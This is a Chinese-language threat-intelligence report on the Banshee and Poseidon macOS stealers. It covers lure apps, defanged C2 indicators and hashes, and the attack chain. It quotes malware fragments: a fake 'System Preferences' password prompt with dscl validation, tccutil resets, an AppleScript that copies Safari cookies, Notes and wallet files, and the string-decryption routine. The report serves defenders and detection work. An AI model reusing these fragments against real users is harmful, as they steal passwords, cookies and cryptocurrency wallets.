# [事件] Poseidon与Banshee Stealer 窃用XProtect解密算法与源码泄露macOS窃密器

* **攻击类型**：密码框诱导 / TCC 权限诱导（冒充企业与效率软件分发 `.dmg` 镜像、诱导绕过 Gatekeeper、调用 `osascript` 弹出伪造系统设置密码框及 `System Events.app` 授权弹窗）
* **活跃时间与地区**：2023 年 4 月 – 2025 年 1 月（2024 年 7 月 `Banshee` 公开以 MaaS 售卖、2024 年 9 月 26 日上线窃用 XProtect 算法的新版并保持超 2 个月零检出、2024 年 10 月 – 12 月爆发多波 GitHub 与钓鱼站投递、2024 年 11 月 23 日源码在 XSS 论坛泄露并于次日宣布停运） · 全球 macOS 企业与个人用户（覆盖约 1.004 亿全球 macOS 用户群体，占全球 PC 市场 15.1%） · 定价月租 1,500 美元 / 买断 2,999–3,000 美元（项目整体曾挂牌 1 BTC 后降至 30,000 美元），招募 2 名核心分销成员按 50%–65% 收益分成；Check Point 在 9 月 26 日后观测到超过 26 起独立传播战役
* **涉事软件与样本**：
  * **恶意家族与团伙**：`Amos Atomic`（`Ping3r`）、`Poseidon` / `RodrigoStealer` / `doshell`（`Rodrigo`）、`Cthulu`（Go 变体，部分被苹果标记为 `MACOS_Soma_D`）、`Banshee Stealer`（Telegram `@kolosain` / XSS 与 Exploit 论坛 `@0xe1`，后源码泄露衍生；关联 Windows 协同载荷 `Lumma Stealer`）
  * **伪装应用与载体**：`Obsidian` 笔记软件、`Telegram`（`Telegram.dmg`）、`TradingView`（`TradingView.dmg`）、`Chrome`、`Zegent`、`Parallels`、`Solara`、`CryptoNews`、`MediaKIT`（`MediaKIT.dmg`）、`Contract.dmg`、`Scrutiny`（隐藏于 `.background` 目录作为掩护）；以及 `Setup` / `Installer` / `Update` 等通用安装镜像（`Software_Installation_Tool.v3.2.zip` -> `Setup_V3.2.dmg` / `Setup_V3.0.dmg`、`Project_v1.2.0.zip` / `install_setup_v1.2.0.dmg`、`Soft.Install.v1.4.zip` -> `Installer.dmg`）
  * **钓鱼域名与仓库**：`hxxps://api7[.]cfd/testet123t/Telegram.dmg`、`hxxps://coincapy[.]com/zx/`、`hxxps://fotor[.]software/MediaKIT`、`hxxps://fotor[.]software/MacOS/Collaboration`、`hxxps://github[.]com/ArvendraChhonkar/todo/releases/download/macosandwindows/`
  * **C2 与中继节点**：`41[.]216.183[.]49`（`hxxp://41[.]216[.]183[.]49/api/send/`）、`41[.]216.183[.]214`、`45[.]142.122[.]92`、`89[.]208.103[.]185`（Cthulu 俄罗斯 IP）；`Lumma` 协同 C2 包括 `authorisev[.]site`、`contemteny[.]site`、`dilemmadu[.]site`、`faulteyotk[.]site`、`forbidstow[.]site`、`goalyfeastz[.]site`、`opposezmny[.]site`、`seallysl[.]site`、`servicedny[.]site` 及 Steam 主页 `hxxps://steamcommunity[.]com/profiles/76561199724331900`
  * **样本哈希**：
    * Banshee SHA-256：`00c68fb8bcb44581f15cb4f888b4dec8cd6d528cacb287dc1bdeeb34299b8c93`、`ce371a92e905d12cb16b5c273429ae91d6ff5485dda04bfedf002d2006856038`、`d04f71711e7749a4ff193843ae9ce852c581e55eaf29b8eec5b36c4b9c8699c2`；macOS 压缩包 release SHA-256：`cdfbcb3d850713c49d451b3e80fb8507f86ba4ad9385e083c2a2bf8d11adc4fb`、`1dcf3b607d2c9e181643dd6bf1fd85e39d3dc4f95b6992e5a435d0d900333416`、`d8ecc92571b3bcd935dcab9cdbeda7c2ebda3021dda013920ace35d294db07be`
    * Atomic / Poseidon / Banshee / Cthulu Mach-O SHA-1：`8695ed26aec4b078fc9bd2b109c733ce5edbd736`（伪装 Obsidian 的 Banshee 泄露加载器）、`d52b66a041f73845f8545e8efd7b518a914de181`（Banshee 变体）、`fc4246fd2bc0deaf03efad77a6c9c208af7a5864`（Poseidon C++ base32 样本）、`a748949cc08f4a68c2915a7bee03b59b1d4598a6`（Go 版 Amos/Poseidon）、`de67e9c087f01f1f2a19ee9432ed73af0c788430`（minizip 样本）、`bdacff3c908127053a7a897b4d362cb4f32f7110` & `a0d47316c6bc400a9333f5b6bfc8a14fb57d6fca`（`SOMA_E` 变体）、`84c981fec74942150120862ce1036f3147301e6b`（RC4 混淆加载器）、`465b1fa15758f758c583ce127c2b991aac5c9a98`（Cthulu Go 样本）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（养号 GitHub 仓库与分端精准识别钓鱼站）

* **行为序列与强迫交互**：
  1. **多波次养号 GitHub 仓库投放**：2024 年 10 月中旬起，攻击团伙先后发起至少三波 GitHub 恶意仓库投递（10 月 18–21 日第一波 9 个仓库仅针对 macOS、10 月 31 日第二波通过 `README` 更新跳转 `github.io` 页面同时投放 Windows 版 `Lumma Stealer` 与 macOS 版 `Banshee Stealer`、11 月 3 日第三波同步下发 `Soft.Install.v1.4.zip` 与 `ExtraModes_v1.6.zip`）。仓库初始创建为空项目并刷出 10–30 个 Star 养号约两周，随后集中伪装为 Adobe 系列或音视频剪辑破解工具发布未设密码的 `.dmg` 压缩包。
  2. **仿冒企业应用与 User-Agent 识别钓鱼页**：在 2024 年 12 月 3 日等独立传播战役中，攻击者搭建高仿 Telegram 聊天、TradingView、Obsidian 等主题钓鱼站（`api7[.]cfd`、`coincapy[.]com`、`fotor[.]software`）。页面加载后先调用 `https://ipapi.co/json/` 获取访客国家与 IP，并解析 `navigator.userAgent`；仅当识别为非移动端的 macOS 设备时展示 `mac.html` 恶意下载链接与安装指引，若为移动设备则跳转 `mobile.html`，若为 Windows/Linux 则隐藏恶意下载入口，同时通过 `sendNotification.php` 向攻击者实时回传访客上线与点击状态。
* **真实诱骗原话 / 界面文案**：

> **【GitHub 假下载页按钮与钓鱼后端状态文案原文】**
> * `"Download for Windows"`（下载 Windows 版）
> * `"Download for macOS"`（下载 macOS 版）
> * `sendNotification.php` 回传按钮触发提示：`"MacOS user is being shown stealer installation instructions"`（正在向 macOS 用户展示窃密器安装指引） / `"MacOS user redirected to stealer page"`（macOS 用户已跳转至窃密页面）

#### 阶段 2：诱导下载与 Gatekeeper 人工绕过（`.dmg` 图文引导与 XProtect 算法窃用）

* **行为序列与强迫交互**：
  1. **伪造 `.dmg` 挂载与 Gatekeeper 绕过引导**：受害者下载并双击挂载名为 `Setup`、`Installer`、`Telegram.dmg` 或 `Obsidian` 的恶意镜像。镜像窗口通过背景图提供图形化操作指引，诱骗用户按“右键 → 打开”等人工操作覆盖苹果 Gatekeeper 与代码签名校验限制；部分载荷在镜像 `.background` 隐藏目录中塞入多份正版软件（如网页抓取工具 `Scrutiny`）的随机命名副本以混淆视听。
  2. **窃用 XProtect 算法实现跨月免杀与反分析**：2024 年 9 月 26 日起的 `Banshee` 新版直接盗用了苹果自家 `XProtect Remediator` 的字符串 XOR 加密算法，加密内置命令、浏览器路径、钱包 ID 与 C2 信息，并在新版中移除了早期“检测到俄语环境即退出”的限制，在 VirusTotal 上持续保持超 2 个月零检出；启动后还通过两次 `fork()` 与 `setsid()` 脱离调试器并执行 `killall Terminal` 关闭终端窗口，将标准输入输出重定向至 `/dev/null` 静默驻留。
  3. **多形态二阶段加载器投递**：部分 `Poseidon` / `Amos` 加载器（如 `84c981fec74942150120862ce1036f3147301e6b`）先将载荷下载至用户 `~/Library/` 下的伪装子目录（如 `test1`、`1111`、`beta1`），再解码执行。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 挂载的 `Setup` 磁盘镜像向受害者展示图形化安装指引，指示其绕过苹果 Gatekeeper 拦截与代码签名限制以运行伪装的企业应用或破解软件安装程序。

#### 阶段 3：端内强迫交互（高仿系统设置密码框诱骗 + `System Events.app` TCC 弹窗）

* **行为序列与强迫交互**：
  1. **高仿 `System Preferences` 密码弹窗与本地验密**：`Banshee` 等变体在静默采集浏览器数据后，调用 `osascript` 弹出带有警告图标与掩码输入栏（`with hidden answer`）的伪造“系统偏好设置”对话框，声称启动应用需要更新系统设置并限定 30 秒倒计时（`giving up after 30`）。
  2. **系统命令即时校验密码真伪**：用户输入的明文开机密码被直接传入 `dscl /Local/Default -authonly <user> <pass>` 进行本地目录服务认证，确保获取真实有效的管理员密码以供后续解密钥匙串。
  3. **`System Events.app` 触发 TCC 弹窗绕过授权**：部分 `Banshee` 变体调用 `RequestFinderAccess` 方法，利用 AppleScript 控制 macOS 系统组件 `System Events.app` 向 `Finder` 请求文件访问权限，弹出系统级授权确认框诱使用户点击 `OK`——无需密码或手动开启完全磁盘访问权限即可直接绕过 `tccutil` 限制复制受保护目录；若 AppleScript 执行失败，则会执行 `tccutil reset AppleEvents` 重置权限并循环重试最多 30 次。
  4. **事后伪造系统不兼容报错掩护退场**：在文件与凭据收集完毕后，恶意程序故意再弹出一个高仿“系统错误”停止图标对话框，谎称当前系统不支持运行该应用，诱导用户误以为软件确实因兼容性问题启动失败而放弃排查。
* **真实诱骗原话 / 界面文案**：

> **【伪造 System Preferences 密码弹窗原文】**
> * 标题：`"System Preferences"`（系统偏好设置）
> * 正文：`"To launch the application, you need to update the system settings \n\nPlease enter your password."`（要启动此应用程序，您需要更新系统设置。\n\n请输入您的密码。）
>
> **【窃密完成后伪造系统报错弹窗原文】**
> * 标题：`"System Error"`（系统错误）
> * 正文：`"This system does not support running this application."`（此系统不支持运行此应用程序。）
> * 按钮：`"OK"`（好）

#### 阶段 4：静音扫荡、压缩加密与中继外传

* **行为序列与强迫交互**：
  1. **静音采集与全量浏览器/钱包收割**：`Banshee` 先执行 `osascript -e 'set volume with output muted'` 将系统音量静音，随后在 `/tmp/$rand10char_dir/` 下建立随机 10 字符暂存目录，分类掠夺：
     * **浏览器凭据与扩展**：遍历 Chrome、Brave、Edge、Vivaldi、Yandex、Opera 凭据及 Safari `Cookies.binarycookies`，并针对硬编码的 50 余个加密货币钱包及 2FA 插件 ID（含 `authenticator.cc`、MetaMask、Phantom、Coinbase Wallet、Trust Wallet、Keplr、TronLink、Ronin、SafePal、Solflare 等）拷贝扩展存储至 `Browsers/`。
     * **桌面钱包与备忘录/本地文件**：提取 Exodus、Electrum、Coinomi、Guarda、Wasabi、Atomic、Ledger 至 `Wallets/`，读取 Apple Notes 数据库 `NoteStore.sqlite`，并经 `Finder` 扫描 Desktop 与 Documents 下小于 `51200` 字节的 `.txt`、`.docx`、`.rtf`、`.doc`、`.wallet`、`.keys`、`.key` 文件至 `FileGrabber/`。
     * **钥匙串与主机指纹**：提取钥匙串密码至 `Passwords/`，调用 `system_profiler SPSoftwareDataType SPHardwareDataType` 与 `curl -s api.ipify.org` 写入含 `"BUILD_ID:"` 的 `system_info.json`。
  2. **打包异或编码与多层中继回传**：将暂存目录打包为 Zip，以战役标识 `BUILD_ID` 为密钥进行 XOR 加密并 Base64 编码，封装进 `output.json`（`{"data": ...}`）后通过 `curl -X POST -H "Content-Type: application/json" --data` 回传。服务端采用“隐蔽中继（Staging/Relay Server）+ 隐藏后台”架构（早期 Django 提供 `/api/send` 与 `/admin/login`，后期演进为仅暴露 `/` 的 FastAPI 中继节点以隐藏真实管理面板）。

---

### 真实样本静态逆向与代码对抗特征

* **1. 窃用 macOS XProtect 字符串 XOR 解密算法（Check Point Research 逆向还原）**：
  `Banshee` 在 2024 年 9 月更新中照搬了苹果 `XProtect Remediator` 二进制内用于加密 YARA 规则的字符串解密例程，以字节偏移移位异或解密 C2、浏览器路径与 AppleScript 命令：
  ```python
  def macos_xprotect_string_decryption(encrypted: bytes, encr_key: int) -> str:
      """
      Author: @Check Point Research
      Decrypts MacOS Xprotect binaries & Banshee Stealer encrypted strings.
      """
      decrypted = "".join(
          chr(
              (encr_key >> ((i * 8) & 0x38) & 0xFF) ^ encrypted[i]
          )
          for i in range(len(encrypted))
      )
      return decrypted.partition("\x00")[0]
  ```
* **2. 多形态脚本混淆与内嵌 AppleScript 文件窃取逻辑**：
  * `Poseidon` C++ 变体（`fc4246fd2bc0deaf03efad77a6c9c208af7a5864`）将恶意 AppleScript 进行 Base32 编码隐藏；`Amos` 2024 秋季加载器（`84c981fec74942150120862ce1036f3147301e6b`）则在 `ABV` 方法中使用 RC4 加密十六进制字符串混淆命令与 C2 地址；另有大量样本引入开源 `minizip`（`mz_zip` 前缀函数）打包窃密文件，或暴露硬编码构建痕迹（`BuilderMAC`、`/Users/ms116/`、类名 `Tools`/`Wallets`/`Browsers`）。
  * `Banshee` 落地 `/tmp/$rand13char` 的文件窃取 AppleScript 关键片段（静音 + 复制 Safari Cookies、Apple Notes 与桌面/文稿敏感小文件）：
  ```applescript
  do shell script "osascript -e 'set volume with output muted'"
  tell application "Finder"
      set macOSVersion to do shell script "sw_vers -productVersion"
      if macOSVersion starts with "10.15" or macOSVersion starts with "10.14" then
          set safariFolder to ((path to library folder from user domain as text) & "Safari:")
      else
          set safariFolder to ((path to library folder from user domain as text) & "Containers:com.apple.Safari:Data:Library:Cookies:")
      end if
      duplicate file "Cookies.binarycookies" of folder safariFolder to folder fileGrabberFolderPath with replacing
      set sourceFilePath to homePath & "Library:Group Containers:group.com.apple.notes:NoteStore.sqlite"
      duplicate file sourceFilePath to folder notesFolderPath with replacing
      set extensionsList to {"txt", "docx", "rtf", "doc", "wallet", "keys", "key"}
      -- 遍历 Desktop 与 Documents 中 size < 51200 的匹配扩展名文件并复制
  end tell
  do shell script "osascript -e 'set volume without output muted'"
  ```
* **3. `osascript` 假系统框与 `tccutil` 重置重试对抗**：
  ```bash
  osascript -e 'display dialog "To launch the application, you need to update the system settings \n\nPlease enter your password." with title "System Preferences" with icon caution default answer "" giving up after 30 with hidden answer'
  dscl /Local/Default -authonly <user> <pass>
  tccutil reset AppleEvents
  osascript -e 'display dialog "This system does not support running this application." with title "System Error" buttons {"OK"} default button "OK" with icon stop'
  ```
* **4. 钓鱼页 OS 分流与访客探针脚本（`mac.html`）**：
  ```javascript
  if (/Macintosh/i.test(userAgent) && !/iPhone|iPad|iPod/i.test(userAgent)) {
    os = '✅ macOS';
  } else if (/iPhone|iPad|iPod|Android/i.test(userAgent)) {
    os = '⚠ Mobile';
    redirectUrl = 'mobile.html';
  }
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [From Amos to Poseidon: A SOC Team's Guide to Detecting macOS Atomic Stealers - SentinelOne](https://www.sentinelone.com/blog/from-amos-to-poseidon-a-soc-teams-guide-to-detecting-macos-atomic-stealers-2024)
  * [Banshee: The Stealer That Stole Code From MacOS XProtect - Check Point Research](https://research.checkpoint.com/2025/banshee-macos-stealer-that-stole-code-from-macos-xprotect)
